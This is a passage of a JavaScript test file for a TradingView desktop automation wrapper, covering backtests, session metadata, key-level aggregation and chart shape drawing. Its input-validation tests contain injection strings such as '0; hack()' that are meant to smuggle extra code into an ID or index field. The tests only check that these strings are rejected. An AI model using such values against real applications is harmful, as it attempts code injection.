test("runBacktest validates inputs and cleans the chart up by default", async () => {
  const cdp = fakeCdp({});
  const tv = new TradingView(cdp);
  for (const bad of ["PUB;abcdef1234567890", "USER;short", "", 'USER;x"); hack(']) {
    assert.throws(() => tv.runBacktest({ pineId: bad }), /pineId must look like/, bad);
  }
  assert.throws(
    () => tv.runBacktest({ pineId: "USER;71f1e4e6807c4bb48bd55edb886908a0", tradesLimit: 501 }),
    /tradesLimit must be/,
  );
  assert.equal(cdp.calls.length, 0);

  await tv.runBacktest({ pineId: "USER;71f1e4e6807c4bb48bd55edb886908a0" });
  const expr = cdp.calls[0];
  assert.ok(expr.includes('"USER;71f1e4e6807c4bb48bd55edb886908a0"'), "pineId quoted as JSON");
  assert.ok(expr.includes("isTVScriptStrategy !== true"), "non-strategy scripts must be refused");
  assert.ok(expr.includes('{ type: "pine", pineId, version: fixedVersion ?? "last" }'), "insert by pine descriptor");
  assert.ok(expr.includes("const keep = false"), "auto-remove is the default");
  assert.ok(expr.includes("chart.removeEntity(studyId)"), "must remove the strategy again");
  assert.ok(expr.includes("if (!keep || failure !== null)"),
    "a failed kept run must still remove its temporary strategy");
  assert.ok(expr.includes("activeDesc === meta.description"),
    "the report must be attributed to OUR strategy before being accepted");
  // re-testing a saved new version keeps the same strategy name, so the
  // previous run must be rejected by object identity, not just by name
  assert.ok(expr.includes("const staleReport = bt.activeStrategyReportData.value()"),
    "the pre-run report must be captured");
  assert.ok(expr.includes("raw !== staleReport"),
    "a leftover report of the same-named strategy must be refused");
  assert.ok(expr.includes("WARNING: the strategy may still be on the chart"),
    "failed cleanup must be reported");

  await tv.runBacktest({ pineId: "USER;71f1e4e6807c4bb48bd55edb886908a0", keepOnChart: true });
  assert.ok(cdp.calls[1].includes("const keep = true"));
});

// BACKLOG 102-22: the backtest's page code run against a fake chart. `fault` makes reading the report throw ("report"),
// shaping it throw ("format"), or never arrive ("timeout"); `removeFails` makes removing the strategy throw.
async function backtestPage({ fault = null, removeFails = false, keepOnChart = false, pineVersion, expectedChart } = {}) {
  const cdp = fakeCdp({});
  const tv = new TradingView(cdp);
  const pineId = "USER;71f1e4e6807c4bb48bd55edb886908a0";
  await tv.runBacktest({ pineId, keepOnChart, pineVersion, chartIndex: pineVersion === undefined ? undefined : 0, expectedChart });
  const removed = [];
  const descriptors = [];
  let reportReads = 0;
  let clock = 0;
  const report = { currency: "USD", performance: { all: { totalTrades: 1 }, initialCapital: 10_000 }, trades: [] };
  const source = { id: () => fault === "same name" ? "other" : "st7", metaInfo: () => ({ description: "My Strategy" }) };
  const bt = {
    activeStrategy: { value: () => {
      if (fault === "format") throw new Error("activeStrategy getter exploded");
      return source;
    } },
    activeStrategyMetaInfo: { value: () => ({ description: "My Strategy" }) },
    activeStrategyReportData: { value: () => {
      reportReads += 1;
      if (reportReads === 1) return null; // the report before this run
      if (fault === "report") throw new Error("report getter exploded");
      if (fault === "empty error") throw new Error("");
      if (fault === "empty string") throw "";
      return fault === "timeout" ? null : report;
    } },
  };
  const chart = {
    createStudy: async (descriptor) => { descriptors.push(plain(descriptor)); return "st7"; },
    symbol: () => "OANDA:EURUSD",
    resolution: () => "5",
    getStudyById: () => ({ getInputValues: () => [
      { id: "pineId", value: pineId }, { id: "pineVersion", value: fault === "wrong version" ? "9.0" : pineVersion },
    ] }),
    removeEntity: (id) => {
      if (removeFails) throw new Error("chart refused the removal");
      removed.push(id);
    },
  };
  // A clock that moves a second per reading and timers that fire at once, so the 20-second wait passes in no time.
  class FakeDate extends Date { static now() { return (clock += 1_000); } }
  const context = vm.createContext({
    Date: FakeDate,
    setTimeout: (fn) => { fn(); return 0; },
    window: { TradingViewApi: {
      activeChart: () => chart,
      activeChartIndex: () => 0,
      studyMetaIntoRepository: () => ({ findById: async (descriptor) => {
        descriptors.push(plain(descriptor));
        return { isTVScriptStrategy: true, description: "My Strategy" };
      } }),
      backtestingStrategyApi: async () => bt,
    } },
  });
  return { outcome: vm.runInContext(cdp.calls[0], context), removed, descriptors };
}

test("a numbered backtest binds the descriptor, active study and actual Pine version", async () => {
  const page = await backtestPage({ pineVersion: "1.0" });
  assert.equal((await page.outcome).totalTrades, 1);
  assert.deepEqual(page.descriptors.map(row => row.version), ["1.0", "1.0"]);
  assert.deepEqual(page.removed, ["st7"]);
  for (const [fault, error] of [["same name", /did not appear/], ["wrong version", /requested fixed Pine version/]]) {
    const rejected = await backtestPage({ fault, pineVersion: "1.0", keepOnChart: true });
    await assert.rejects(rejected.outcome, error);
    assert.deepEqual(rejected.removed, ["st7"]);
  }
});

test("a fixed experiment rejects a changed symbol or timeframe before creating a strategy", async () => {
  for (const expectedChart of [{ symbol: "OANDA:GBPUSD", resolution: "5" }, { symbol: "OANDA:EURUSD", resolution: "60" }]) {
    const page = await backtestPage({ pineVersion: "1.0", expectedChart });
    await assert.rejects(page.outcome, /active chart symbol or timeframe does not match/);
    assert.deepEqual(page.descriptors, []);
    assert.deepEqual(page.removed, []);
  }
});

test("a backtest that fails after placing its strategy removes it, kept or not, and names the cause", async () => {
  const causes = {
    report: /^report getter exploded — the strategy was removed from the chart$/,
    format: /^activeStrategy getter exploded — the strategy was removed from the chart$/,
    timeout: /^backtest report did not appear within 20s .* — the strategy was removed from the chart$/,
    // A cause with no message is a failure all the same, and is described.
    "empty error": /^the page threw an error with no message — the strategy was removed from the chart$/,
    "empty string": /^the page threw an empty string — the strategy was removed from the chart$/,
  };
  for (const [fault, cause] of Object.entries(causes)) {
    for (const keepOnChart of [false, true]) {
      const page = await backtestPage({ fault, keepOnChart });
      await assert.rejects(page.outcome, (error) => cause.test(error.message), `${fault}, keep ${keepOnChart}`);
      assert.deepEqual(page.removed, ["st7"], `${fault}, keep ${keepOnChart}`);
    }
  }
});

test("when removing the strategy fails too, the cause still leads and the study is named", async () => {
  const failed = await backtestPage({ fault: "report", removeFails: true });
  await assert.rejects(failed.outcome, (error) => error.message ===
    "report getter exploded — WARNING: the strategy may still be on the chart as study st7 (removing it failed: chart refused the removal)");
  // A run that succeeded but could not remove its strategy returns the study id, so the caller can remove it.
  const succeeded = await backtestPage({ removeFails: true });
  const result = await succeeded.outcome;
  assert.deepEqual([result.studyId, result.keptOnChart, result.removedFromChart], ["st7", false, false]);
  assert.match(result.warning, /could not remove the strategy from the chart: chart refused the removal/);
});

test("a successful backtest removes its strategy unless asked to keep it", async () => {
  const removedRun = await backtestPage();
  const removed = await removedRun.outcome;
  assert.deepEqual([removed.studyId, removed.keptOnChart, removed.removedFromChart, removed.totalTrades], [null, false, true, 1]);
  assert.deepEqual(removedRun.removed, ["st7"]);
  const keptRun = await backtestPage({ keepOnChart: true });
  const kept = await keptRun.outcome;
  assert.deepEqual([kept.studyId, kept.keptOnChart, kept.removedFromChart], ["st7", true, false]);
  assert.deepEqual(keptRun.removed, []);
});

test("getChartRect validates the index and reads the chart container rect", async () => {
  const cdp = fakeCdp({ x: 0, y: 0, width: 100, height: 100, devicePixelRatio: 2 });
  const tv = new TradingView(cdp);
  assert.throws(() => tv.getChartRect(-1), /chartIndex must be/);
  assert.throws(() => tv.getChartRect(1.5), /chartIndex must be/);
  assert.throws(() => tv.getChartRect("0; hack()"), /chartIndex must be/);
  assert.equal(cdp.calls.length, 0);

  await tv.getChartRect(1);
  const expr = cdp.calls[0];
  assert.ok(expr.includes('querySelectorAll(".chart-container")'));
  assert.ok(expr.includes("out of range"), "must fail clearly for a missing chart");
  assert.ok(expr.includes("devicePixelRatio"));
});

test("getWatchlists fetches the symbols_list API with the app session", async () => {
  const cdp = fakeCdp([]);
  const tv = new TradingView(cdp);
  await tv.getWatchlists();
  const expr = cdp.calls[0];
  assert.ok(expr.includes("https://www.tradingview.com/api/v1/symbols_list/custom/"));
  assert.ok(expr.includes('credentials: "include"'), "must use the logged-in session");
  assert.ok(expr.includes('startsWith("###")'), "must handle section headers");
});

test("getChartContext returns the page value as-is", async () => {
  const ctx = { layoutName: "L", activeChartIndex: 0, chartsCount: 1, charts: [] };
  const tv = new TradingView(fakeCdp(ctx));
  assert.deepEqual(await tv.getChartContext(), ctx);
});

test("getExecutionQuotes reads bounded live quote and session fields from every chart", async () => {
  const cdp = fakeCdp([]);
  const tv = new TradingView(cdp);
  await tv.getExecutionQuotes();
  const expr = cdp.calls[0];
  assert.ok(expr.includes("series.quotes"));
  assert.ok(expr.includes("quote.lp_time"));
  assert.ok(expr.includes("quote.current_session"));
  assert.ok(expr.includes("quote.hub_rt_loaded"));
  assert.ok(expr.includes("info.session"));
});

test("getTradingSessionMetadata executes a bounded calendar-only read bound to an explicit chart", async () => {
  const cdp = fakeCdp();
  await new TradingView(cdp).getTradingSessionMetadata(1);
  const info = { full_name: "PEPPERSTONE:MXNJPY", timezone: "America/New_York", session: "1700-1659:2345|1700-1655:6",
    session_holidays: "20261225", corrections: "1700-1400:20261224", subsession_id: "regular",
    subsessions: [{ id: "regular", session: "1700-1659:2345|1700-1655:6", ignored: "unrelated" }], private_account: "DO_NOT_READ" };
  const context = { window: { TradingViewApi: { chart: (index) => {
    assert.equal(index, 1);
    return { symbol: () => "PEPPERSTONE:MXNJPY", resolution: () => "240", chartModel: () => ({ mainSeries: () => ({ symbolInfo: () => info }) }) };
  } } } };
  const value = JSON.parse(JSON.stringify(vm.runInNewContext(cdp.calls[0], context)));
  assert.equal(value.chartIndex, 1); assert.equal(value.symbol, info.full_name); assert.equal(value.fullName, info.full_name);
  assert.equal(value.sessionHolidays, "20261225"); assert.equal(value.corrections, "1700-1400:20261224");
  assert.deepEqual(value.subsessions, [{ id: "regular", session: info.session }]);
  assert.equal(JSON.stringify(value).includes("DO_NOT_READ"), false);
  assert.deepEqual(Object.keys(value).sort(), ["source", "chartIndex", "symbol", "resolution", "fullName", "timezone", "session", "sessionHolidays", "corrections", "subsessionId", "subsessions"].sort());
  info.session = "x".repeat(4097);
  assert.throws(() => vm.runInNewContext(cdp.calls[0], context), /oversized/);
  info.session = "24x7"; info.subsessions = Array.from({ length: 17 }, () => ({ id: "x" }));
  assert.throws(() => vm.runInNewContext(cdp.calls[0], context), /oversized/);
  assert.throws(() => new TradingView(cdp).getTradingSessionMetadata(-1), /chartIndex/);
});

test("indicator values and graphics expose the is_price_study flag", async () => {
  const cdp = fakeCdp([]);
  const tv = new TradingView(cdp);
  await tv.getIndicatorValues();
  await tv.getIndicatorGraphics();
  for (const expr of cdp.calls) {
    assert.ok(expr.includes("is_price_study"), "metaInfo flag must be read");
  }
});

/** Fake CdpClient that returns one queued result (or Error) per evaluate call. */
function fakeCdpSeq(results) {
  const calls = [];
  let i = 0;
  return {
    calls,
    evaluate(expression) {
      calls.push(expression);
      const r = results[i++];
      return r instanceof Error ? Promise.reject(r) : Promise.resolve(r);
    },
  };
}

// getKeyLevels evaluates in a fixed order: OHLCV, then values, then graphics.
const keyLevelsOhlcv = {
  symbol: "OANDA:EURUSD",
  resolution: "1D",
  count: 1,
  bars: [{ time: 1000, timeIso: "x", open: 100, high: 100, low: 100, close: 100, volume: 1 }],
};
const keyLevelsValues = [
  // oscillator pane: its "prices" must never become levels
  { id: "a", name: "RSI", isPriceStudy: false, plots: [], bars: [{ time: 1000, values: { Signal: 100.5 } }] },
  {
    id: "b",
    name: "SR",
    isPriceStudy: true,
    plots: [],
    bars: [
      {
        time: 1000,
        // high / close / plot_5 are in-band but generically titled: the
        // current bar's own prices must not come back as "key levels"
        values: { R1: 102, S1: 98, Far: 200, Txt: "x", Nul: null, high: 100.4, close: 100.1, plot_5: 99.8 },
      },
    ],
  },
  // no flag at all: keep (only an explicit false excludes)
  { id: "c", name: "NoFlag", plots: [], bars: [{ time: 1000, values: { Pivot: 99 } }] },
];
const keyLevelsGraphics = [
  {
    id: "d",
    name: "SMC",
    isPriceStudy: true,
    totals: { labels: 1, lines: 3, boxes: 1 },
    labels: [{ time: 1500, price: 99.5, text: "OB", size: null }],
    lines: [
      { time1: 1, price1: 101, time2: 2000, price2: 101, extend: "right", width: 1 },
      { time1: 1, price1: 101, time2: 2000, price2: 101, extend: "right", width: 1 }, // duplicate
      { time1: 1, price1: 90, time2: 2000, price2: 101.5, extend: null, width: 1 }, // sloped
    ],
    boxes: [{ time1: 1, time2: 2000, priceHigh: 102.5, priceLow: 97.5, text: "FVG" }],
  },
  {
    id: "e",
    name: "OscDraw",
    isPriceStudy: false,
    totals: { labels: 1, lines: 0, boxes: 0 },
    labels: [{ time: 1, price: 100.2, text: "osc", size: null }],
    lines: [],
    boxes: [],
  },
];

test("getKeyLevels validates inputs before touching the page", async () => {
  const cdp = fakeCdp();
  const tv = new TradingView(cdp);
  for (const bad of [0, -1, 51, NaN]) {
    await assert.rejects(() => tv.getKeyLevels({ rangePercent: bad }), /rangePercent must be/, String(bad));
  }
  for (const bad of [0, 201, 1.5]) {
    await assert.rejects(() => tv.getKeyLevels({ limit: bad }), /limit must be/, String(bad));
  }
  await assert.rejects(() => tv.getKeyLevels({ chartIndex: -1 }), /chartIndex must be/);
  assert.equal(cdp.calls.length, 0, "no expression should reach the page");
});

test("getKeyLevels aggregates plots, horizontal lines, box edges and labels near price", async () => {
  const cdp = fakeCdpSeq([keyLevelsOhlcv, keyLevelsValues, keyLevelsGraphics]);
  const tv = new TradingView(cdp);
  const r = await tv.getKeyLevels();

  assert.equal(r.symbol, "OANDA:EURUSD");
  assert.equal(r.price, 100);
  assert.equal(r.rangePercent, 3);
  // sorted by absolute distance; duplicates collapsed; oscillators, the
  // out-of-band plot (200), non-numeric values, sloped lines and
  // generically-titled plots (high/close/plot_5) excluded
  assert.deepEqual(
    r.levels.map((l) => [l.price, l.kind, l.study, l.detail]),
    [
      [99.5, "label", "SMC", "OB"],
      [99, "plot", "NoFlag", "Pivot"],
      [101, "line", "SMC", "horizontal line (extend: right)"],
      [102, "plot", "SR", "R1"],
      [98, "plot", "SR", "S1"],
      [102.5, "box", "SMC", "box top: FVG"],
      [97.5, "box", "SMC", "box bottom: FVG"],
    ],
  );
  assert.equal(r.count, 7);
  assert.equal(r.levels[0].distancePercent, -0.5);
  assert.equal(r.levels[3].distancePercent, 2);
  assert.ok(!JSON.stringify(r).includes("100.5"), "oscillator values must not leak");
  for (const near of [100.4, 100.1, 99.8]) {
    assert.ok(
      !r.levels.some((l) => l.price === near),
      `generic plot value ${near} must not become a level`,
    );
  }
});

test("getKeyLevels includeAllPlots keeps generically-titled plots", async () => {
  const tv = new TradingView(fakeCdpSeq([keyLevelsOhlcv, keyLevelsValues, keyLevelsGraphics]));
  const r = await tv.getKeyLevels({ includeAllPlots: true });
  for (const near of [100.4, 100.1, 99.8]) {
    assert.ok(r.levels.some((l) => l.price === near), `expected ${near} with includeAllPlots`);
  }
});

test("getKeyLevels honors rangePercent and limit", async () => {
  const narrow = new TradingView(fakeCdpSeq([keyLevelsOhlcv, keyLevelsValues, keyLevelsGraphics]));
  const r1 = await narrow.getKeyLevels({ rangePercent: 1 });
  assert.deepEqual(r1.levels.map((l) => l.price), [99.5, 99, 101]);

  const limited = new TradingView(fakeCdpSeq([keyLevelsOhlcv, keyLevelsValues, keyLevelsGraphics]));
  const r2 = await limited.getKeyLevels({ limit: 2 });
  assert.deepEqual(r2.levels.map((l) => l.price), [99.5, 99]);
  assert.equal(r2.count, 2);
});

test("getKeyLevels treats a chart without indicators as zero levels", async () => {
  const noStudies = new Error("no indicators on this chart");
  const tv = new TradingView(fakeCdpSeq([keyLevelsOhlcv, noStudies, noStudies]));
  const r = await tv.getKeyLevels();
  assert.equal(r.count, 0);
  assert.deepEqual(r.levels, []);
});

test("getKeyLevels propagates real failures instead of hiding them", async () => {
  const tv = new TradingView(
    fakeCdpSeq([keyLevelsOhlcv, keyLevelsValues, new Error("TradingView desktop app is not reachable")]),
  );
  await assert.rejects(() => tv.getKeyLevels(), /not reachable/);

  const noBars = new TradingView(fakeCdpSeq([{ ...keyLevelsOhlcv, bars: [] }]));
  await assert.rejects(() => noBars.getKeyLevels(), /no bar data loaded/);
});

function chartShape(id, name, points, text) {
  return {
    id,
    name,
    points,
    text,
    getPoints() { return this.points; },
    getProperties() {
      return { childs: () => ({ text: { state: () => this.text } }) };
    },
  };
}

function inPageShapeCdp(chart) {
  let now = 0;
  const calls = [];
  class TestDate extends Date {
    static now() { return now; }
  }
  return {
    calls,
    evaluate(expression) {
      calls.push(expression);
      return vm.runInNewContext(expression, {
        window: { TradingViewApi: { activeChart: () => chart, chart: () => chart } },
        Date: TestDate,
        setTimeout(callback, delay) {
          now += delay;
          callback();
          return 0;
        },
      });
    },
  };
}

test("listChartShapes evaluates and returns the chart's current ids and names", async () => {
  const chart = { getAllShapes: () => [{ id: "shape-1", name: "horizontal_line" }] };
  const cdp = inPageShapeCdp(chart);
  const shapes = await new TradingView(cdp).listChartShapes();
  assert.deepEqual(JSON.parse(JSON.stringify(shapes)), [{ id: "shape-1", name: "horizontal_line" }]);
  assert.equal(cdp.calls.length, 1);
});

test("createChartShapes waits for settled shapes and retries without rejected overrides", async () => {
  const live = new Map();
  const desired = [{ time: 100, price: 1.25 }];
  let reads = 0;
  let pending = null;
  let attempts = 0;
  const chart = {
    getAllShapes() {
      reads += 1;
      if (pending && reads >= 3) live.set(pending.id, pending);
      return [...live.values()].map(({ id, name }) => ({ id, name }));
    },
    getShapeById(id) { return live.get(id); },
    createMultipointShape(points, options) {
      attempts += 1;
      if (options.overrides) throw new Error("unsupported override");
      pending = chartShape("created-1", options.shape, points, options.text);
      return pending.id;
    },
  };
  const result = await new TradingView(inPageShapeCdp(chart)).createChartShapes([{
    shape: "horizontal_line",
    points: desired,
    text: "ENTRY 1.25",
    overrides: { color: "#2962FF" },
  }]);

  assert.equal(attempts, 2);
  assert.ok(reads >= 3, "the method polls until the model exposes the shape");
  assert.equal(result.overrides_dropped, 1);
  assert.deepEqual(JSON.parse(JSON.stringify(result.added)), [{ id: "created-1", name: "horizontal_line", spec_index: 0 }]);
  assert.equal(result.unmatched_new, 0);
  assert.deepEqual(JSON.parse(JSON.stringify(result.errors)), []);
});

test("createChartShapes ignores a foreign shape whose type, text, prices or point count do not match", async () => {
  const live = new Map();
  const intendedPoints = [{ time: 100, price: 1.25 }];
  const chart = {
    getAllShapes() {
      return [...live.values()].map(({ id, name }) => ({ id, name }));
    },
    getShapeById(id) { return live.get(id); },
    createMultipointShape(points, options) {
      // Only the returned id can be eligible, regardless of insertion order.
      live.set("foreign-count", chartShape("foreign-count", options.shape, [...points, ...points], options.text));
      live.set("foreign-type", chartShape("foreign-type", "trend_line", points, options.text));
      live.set("foreign-text", chartShape("foreign-text", options.shape, points, "USER LINE"));
      live.set("foreign-points", chartShape("foreign-points", options.shape, [{ time: 100, price: 1.26 }], options.text));
      live.set("ours", chartShape("ours", options.shape, points, options.text));
      return "ours";
    },
  };
  const result = await new TradingView(inPageShapeCdp(chart)).createChartShapes([{
    shape: "horizontal_line",
    points: intendedPoints,
    text: "ENTRY 1.25",
  }]);

  assert.deepEqual(JSON.parse(JSON.stringify(result.added)), [{ id: "ours", name: "horizontal_line", spec_index: 0 }]);
  assert.equal(result.after_count, 5);
  assert.equal(result.unmatched_new, 4);
});

test("createChartShapes names the request each shape matched and counts a shape the chart stored differently", async () => {
  const live = new Map();
  let next = 0;
  const chart = {
    getAllShapes() {
      return [...live.values()].map(({ id, name }) => ({ id, name }));
    },
    getShapeById(id) { return live.get(id); },
    createMultipointShape(points, options) {
      next += 1;
      // The chart stores the first request at another price and the second as sent.
      const stored = next === 1 ? points.map((point) => ({ ...point, price: point.price + 0.00001 })) : points;
      live.set("shape-" + next, chartShape("shape-" + next, options.shape, stored, options.text));
      return "shape-" + next;
    },
  };
  const result = await new TradingView(inPageShapeCdp(chart)).createChartShapes([
    { shape: "horizontal_line", points: [{ time: 100, price: 1.25 }], text: "ENTRY 1.25" },
    { shape: "horizontal_line", points: [{ time: 100, price: 1.2 }], text: "STOP 1.20" },
  ]);

  assert.deepEqual(JSON.parse(JSON.stringify(result.added)), [{ id: "shape-2", name: "horizontal_line", spec_index: 1 }]);
  assert.equal(result.unmatched_new, 1);
  assert.equal(result.expected, 2);
  assert.equal(result.after_count, 2);
});

test("createChartShapes matches a shape whose time the chart moved, and checks the returned id", async () => {
  // Seen live on a weekly chart: a bar-open time comes back as the trading day of the bar before.
  const requested = { time: 1_796_594_400, price: 0.60878 };
  const spec = { shape: "horizontal_line", points: [requested], text: "ENTRY LIMIT 0.60878" };
  const chartStoring = (storedShapes) => {
    const live = new Map();
    return {
      getAllShapes() {
        return [...live.values()].map(({ id, name }) => ({ id, name }));
      },
      getShapeById(id) { return live.get(id); },
      createMultipointShape(points, options) {
        for (const [id, time] of storedShapes) live.set(id, chartShape(id, options.shape, [{ ...points[0], time }], options.text));
        return storedShapes.at(-1)[0];
      },
    };
  };

  const moved = await new TradingView(inPageShapeCdp(chartStoring([["moved", 1_795_996_800]]))).createChartShapes([spec]);
  assert.deepEqual(JSON.parse(JSON.stringify(moved.added)), [{ id: "moved", name: "horizontal_line", spec_index: 0 }]);
  assert.equal(moved.unmatched_new, 0);

  const both = await new TradingView(inPageShapeCdp(chartStoring([["other-time", 1_795_996_800], ["same-time", requested.time]])))
    .createChartShapes([spec]);
  assert.deepEqual(JSON.parse(JSON.stringify(both.added)), [{ id: "same-time", name: "horizontal_line", spec_index: 0 }]);
  assert.equal(both.unmatched_new, 1);
});

// A chart that keeps a drawing's time the way TradingView does. Weekly bars open on Sunday at
// 22:00 UTC and the drawing API names each bar by its trading day at 00:00 UTC, two hours later.
// A time is placed on the last bar whose own form of the time is not after it.
const WEEK = 604_800;
const FIRST_WEEKLY_OPEN = 1_794_175_200; // 2026-11-08T22:00:00Z
function barChart(options = {}) {
  const resolution = options.resolution ?? "1W";
  const step = options.step ?? WEEK;
  const shift = options.shift ?? 7_200;
  const calendar = /^\d*[DWM]$/.test(resolution);
  const items = Array.from({ length: 6 }, (_, position) => ({
    ...(options.withoutBarIndex ? {} : { index: 294 + position }),
    value: [FIRST_WEEKLY_OPEN + position * step, 1, 2, 0.5, 1.5],
  }));
  const own = (barTime) => (calendar ? barTime + shift : barTime);
  const live = new Map();
  const sent = [];
  const conversions = [];
  let next = 0;
  let lastBarTime = null;
  const chart = {
    items,
    live,
    sent,
    conversions,
    resolution: () => resolution,
    chartModel: () => ({ mainSeries: () => ({ bars: () => ({ _items: items }) }) }),
    getAllShapes() {
      return [...live.values()].map(({ id, name }) => ({ id, name }));
    },
    getShapeById(id) { return live.get(id); },
    createMultipointShape(points, shapeOptions) {
      sent.push(points.map((point) => point.time));
      if (options.rejectOverrides && shapeOptions.overrides) throw new Error("unsupported override");
      next += 1;
      const id = "shape-" + next;
      const shape = chartShape(id, shapeOptions.shape, points, shapeOptions.text);
      const indexes = points.map((point) => {
        const bars = items.filter((item) => own(item.value[0]) <= point.time);
        return (bars.at(-1)?.index ?? 0) + (options.indexOffset ?? 0);
      });
      if (options.rawPoints !== "absent") {
        shape.getRawPoints = () => {
          if (options.rawPoints === "throws") throw new Error("not ready");
          if (options.rawPoints === "reversed") return [...indexes].reverse().map((index) => ({ index, price: 1 }));
          if (options.rawPoints === "short") return indexes.slice(1).map((index) => ({ index, price: 1 }));
          if (options.rawPoints === "no_index") return indexes.map(() => ({ price: 1 }));
          return indexes.map((index, position) => ({ index, price: points[position].price }));
        };
      }
      live.set(id, shape);
      return id;
    },
  };
  if (options.conversion !== "absent") {
    chart._convertTimeToPublic = (time) => {
      conversions.push(time);
      lastBarTime = time;
      return options.conversion === "not_a_number" ? Number.NaN : time + shift;
    };
    if (options.conversion !== "forward_only") chart._convertTimeFromPublic = (time) => {
      // "not_a_number" claims to lead back to the bar although it never produced a time.
      if (options.conversion === "not_a_number") return lastBarTime;
      return options.conversion === "no_round_trip" ? time - shift - 60 : time - shift;
    };
  }
  return chart;
}
const plainResult = (value) => JSON.parse(JSON.stringify(value));

test("createChartShapes sends a bar-anchored point in the chart's own time and reads its bar back", async () => {
  const chart = barChart();
  const target = chart.items[2];
  const result = await new TradingView(inPageShapeCdp(chart)).createChartShapes([
    { shape: "horizontal_line", points: [{ time: target.value[0], price: 1.2 }], text: "STOP 1.20" },
    { shape: "text", points: [{ time: target.value[0], price: 1.3 }], text: "HH 1.30", bar_anchored: true },
    {
      shape: "trend_line",
      points: [{ time: chart.items[0].value[0], price: 1.1 }, { time: chart.items[4].value[0], price: 1.4 }],
      text: "HIGH TREND",
      bar_anchored: true,
    },
  ]);

  // The plain request keeps its time; the anchored ones go out as the trading day.
  assert.deepEqual(plainResult(chart.sent), [
    [target.value[0]],
    [target.value[0] + 7_200],
    [chart.items[0].value[0] + 7_200, chart.items[4].value[0] + 7_200],
  ]);
  assert.deepEqual(plainResult(result.added), [
    { id: "shape-1", name: "horizontal_line", spec_index: 0 },
    { id: "shape-2", name: "text", spec_index: 1, bar_anchor: "verified" },
    { id: "shape-3", name: "trend_line", spec_index: 2, bar_anchor: "verified" },
  ]);
  assert.deepEqual(plainResult(result.errors), []);
  // The unconverted time is the live finding: it sits one bar early.
  assert.equal(chart.live.get("shape-1").getRawPoints()[0].index, target.index - 1);
  assert.equal(chart.live.get("shape-2").getRawPoints()[0].index, target.index);
});

test("createChartShapes keeps the chart's own time when it retries without rejected overrides", async () => {
  const chart = barChart({ rejectOverrides: true });
  const target = chart.items[3];
  const result = await new TradingView(inPageShapeCdp(chart)).createChartShapes([
    { shape: "text", points: [{ time: target.value[0], price: 1.3 }], text: "HH 1.30", overrides: { bold: true }, bar_anchored: true },
  ]);
  assert.deepEqual(plainResult(chart.sent), [[target.value[0] + 7_200], [target.value[0] + 7_200]]);
  assert.equal(result.overrides_dropped, 1);
  assert.deepEqual(plainResult(result.added), [{ id: "shape-1", name: "text", spec_index: 0, bar_anchor: "verified" }]);
});

test("createChartShapes reports a shape that the chart put on another bar", async () => {
  const spec = (chart) => ({
    shape: "trend_line",
    points: [{ time: chart.items[1].value[0], price: 1.1 }, { time: chart.items[3].value[0], price: 1.4 }],
    text: "LOW TREND",
    bar_anchored: true,
  });
  for (const [options, expected] of [
    [{ indexOffset: -1 }, "mismatch"],
    [{ indexOffset: 1 }, "mismatch"],
    [{ rawPoints: "reversed" }, "mismatch"],
    [{ rawPoints: "short" }, "unverified"],
    [{ rawPoints: "no_index" }, "unverified"],
    [{ rawPoints: "absent" }, "unverified"],
    [{ rawPoints: "throws" }, "unverified"],
    [{ withoutBarIndex: true }, "unverified"],
    [{}, "verified"],
  ]) {
    const chart = barChart(options);
    const result = await new TradingView(inPageShapeCdp(chart)).createChartShapes([spec(chart)]);
    assert.deepEqual(plainResult(result.added),
      [{ id: "shape-1", name: "trend_line", spec_index: 0, bar_anchor: expected }], JSON.stringify(options));
    assert.equal(result.unmatched_new, 0);
  }
});

test("createChartShapes draws nothing when a bar-anchored request cannot be placed", async () => {
  const requests = (chart, time) => [
    { shape: "horizontal_line", points: [{ time: chart.items[5].value[0], price: 1.2 }], text: "ENTRY 1.20" },
    { shape: "text", points: [{ time, price: 1.3 }], text: "HH 1.30", bar_anchored: true },
    { shape: "text", points: [{ time, price: 1.1 }], text: "LL 1.10", bar_anchored: true },
  ];
  for (const [options, time, message] of [
    [{ conversion: "absent" }, null, "this TradingView build has no bar time conversion for a 1W chart (request 2, 3)"],
    [{ conversion: "forward_only" }, null, "this TradingView build has no bar time conversion for a 1W chart (request 2, 3)"],
    [{ conversion: "no_round_trip" }, null,
      "the chart's time conversion does not lead back to the bar at 2026-11-22T22:00:00.000Z (request 2, 3)"],
    [{ conversion: "not_a_number" }, null,
      "the chart's time conversion does not lead back to the bar at 2026-11-22T22:00:00.000Z (request 2, 3)"],
    [{}, FIRST_WEEKLY_OPEN - 1, "no loaded bar at or before 2026-11-08T21:59:59.000Z (request 2, 3)"],
    [{ resolution: "60", step: 3_600 }, FIRST_WEEKLY_OPEN - 1, "no loaded bar at or before 2026-11-08T21:59:59.000Z (request 2, 3)"],
    [{}, Number.NaN, "no loaded bar at or before null (request 2, 3)"],
  ]) {
    const chart = barChart(options);
    const result = await new TradingView(inPageShapeCdp(chart))
      .createChartShapes(requests(chart, time === null ? chart.items[2].value[0] : time));
    assert.deepEqual(plainResult(result.errors), [message]);
    assert.deepEqual([plainResult(result.added), result.expected, result.after_count, chart.sent.length, chart.live.size],
      [[], 0, 0, 0, 0], message);
  }
});

test("createChartShapes names each unplaceable request once per reason", async () => {
  const chart = barChart();
  const result = await new TradingView(inPageShapeCdp(chart)).createChartShapes([
    { shape: "text", points: [{ time: FIRST_WEEKLY_OPEN - 1, price: 1.3 }], text: "A", bar_anchored: true },
    { shape: "text", points: [{ time: chart.items[2].value[0], price: 1.3 }], text: "B", bar_anchored: true },
    { shape: "text", points: [{ time: FIRST_WEEKLY_OPEN - WEEK, price: 1.3 }], text: "C", bar_anchored: true },
  ]);
  assert.deepEqual(plainResult(result.errors), [
    "no loaded bar at or before 2026-11-08T21:59:59.000Z (request 1)",
    "no loaded bar at or before 2026-11-01T22:00:00.000Z (request 3)",
  ]);
  assert.equal(chart.sent.length, 0);
});

test("createChartShapes leaves an intraday bar time as it is and snaps a time between bars to the bar before", async () => {
  // A 4-hour chart: the conversion exists on the page but must not be used for intraday bars.
  const chart = barChart({ resolution: "240", step: 14_400 });
  const target = chart.items[3];
  const result = await new TradingView(inPageShapeCdp(chart)).createChartShapes([
    { shape: "text", points: [{ time: target.value[0], price: 1.3 }], text: "HH 1.30", bar_anchored: true },
    {
      shape: "rectangle",
      points: [{ time: target.value[0] - 3_600, price: 1.1 }, { time: target.value[0], price: 1.2 }],
      text: "SUP 1.10",
      bar_anchored: true,
    },
  ]);
  assert.deepEqual(chart.conversions, []);
  assert.deepEqual(plainResult(chart.sent), [[target.value[0]], [chart.items[2].value[0], target.value[0]]]);
